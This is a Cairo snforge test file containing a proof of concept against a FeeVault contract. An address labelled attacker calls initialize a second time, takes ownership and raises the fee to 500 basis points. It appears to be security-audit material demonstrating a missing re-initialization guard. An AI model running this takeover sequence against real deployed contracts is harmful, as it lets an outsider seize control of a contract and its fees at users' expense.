use app::{IFeeVaultDispatcher, IFeeVaultDispatcherTrait};
use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address};
use starknet::ContractAddress;

#[test]
fn poc_reinitialize_takes_ownership() {
    let (addr, _) = declare("FeeVault").unwrap().contract_class().deploy(@array![]).unwrap();
    let v = IFeeVaultDispatcher { contract_address: addr };
    let owner: ContractAddress = 0x1.try_into().unwrap();
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    start_cheat_caller_address(addr, owner);
    v.initialize(owner, 30);
    start_cheat_caller_address(addr, attacker);
    v.initialize(attacker, 500);
    assert(v.owner() == attacker, 'takeover failed');
    v.set_fee(500);
    assert(v.fee_bps() == 500, 'fee not set');
}
